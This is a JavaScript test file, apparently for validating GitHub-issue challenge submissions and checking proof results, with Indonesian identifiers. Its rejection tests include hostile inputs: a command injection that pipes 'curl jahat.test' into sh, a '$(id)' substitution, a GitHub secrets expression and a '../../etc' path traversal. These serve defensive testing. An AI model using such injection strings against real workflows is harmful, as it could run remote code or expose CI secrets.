import assert from 'node:assert/strict';
import { test } from 'node:test';
import { bacaPengajuan } from './baca-pengajuan.mjs';
import { cocokkan } from './periksa-bukti.mjs';

const commit = 'a'.repeat(40);
const isi = (repo, c = commit, ch = 'fe-001') => `### Repo\n\n${repo}\n\n### Commit\n\n${c}\n\n### Challenge\n\n${ch}\n`;

test('pengajuan wajar diterima', () => {
  assert.deepEqual(bacaPengajuan(isi('rina/upskill-frontend'), 'Rina'), { sah: true, repo: 'rina/upskill-frontend', commit, challenge: 'fe-001' });
});
for (const [nama, teks] of Object.entries({
  'perintah shell di repo': isi('rina/x"; curl jahat.test | sh; "'),
  'substitusi perintah': isi('rina/$(id)'),
  'ekspresi GitHub di commit': isi('rina/x', '${{ secrets.GITHUB_TOKEN }}'),
  'baris tambahan di commit': isi('rina/x', `${commit}\nlulus=true`),
  'path keluar folder di challenge': isi('rina/x', commit, '../../etc'),
  'kolom ditulis dua kali': `${isi('rina/x')}\n### Repo\n\nbudi/x\n`,
  'repo milik orang lain': isi('budi/x'),
  'isi kosong': '',
})) test(`ditolak: ${nama}`, () => assert.equal(bacaPengajuan(teks, 'rina').sah, false));

const pengajuan = { nomor: 'P-1', seed: 's', repo: 'rina/x', commit, challenge: 'fe-001', dibuat: '2026-12-25T00:00:00Z', batas: '2026-12-26T00:00:00Z' };
const hasil = { nomor: 'P-1', seed: 's', repo: 'rina/x', commit, challenge: 'fe-001', lulus: true };
const waktuTandaTangan = '2026-12-25T10:00:00Z';
const putus = (h, p, k) => cocokkan({ ...hasil, ...h }, { ...pengajuan, ...p }, { waktuTandaTangan, ...k }).diterima;
test('bukti cocok diterima', () => assert.equal(putus(), true));
test('ditolak: belum lolos atau lulus bukan boolean', () => { assert.equal(putus({ lulus: false }), false); assert.equal(putus({ lulus: 'true' }), false); });
test('ditolak: nomor sudah dipakai', () => assert.equal(putus({}, {}, { sekarangDipakai: ['P-1'] }), false));
test('ditolak: terlambat', () => assert.equal(putus({}, {}, { waktuTandaTangan: '2026-12-26T00:00:01Z' }), false));
test('ditolak: waktu tidak terbaca', () => assert.equal(putus({}, {}, { waktuTandaTangan: 'x' }), false));
test('ditolak: bukti lebih tua dari pengajuan', () => assert.equal(putus({}, {}, { waktuTandaTangan: '2026-12-24T00:00:00Z' }), false));
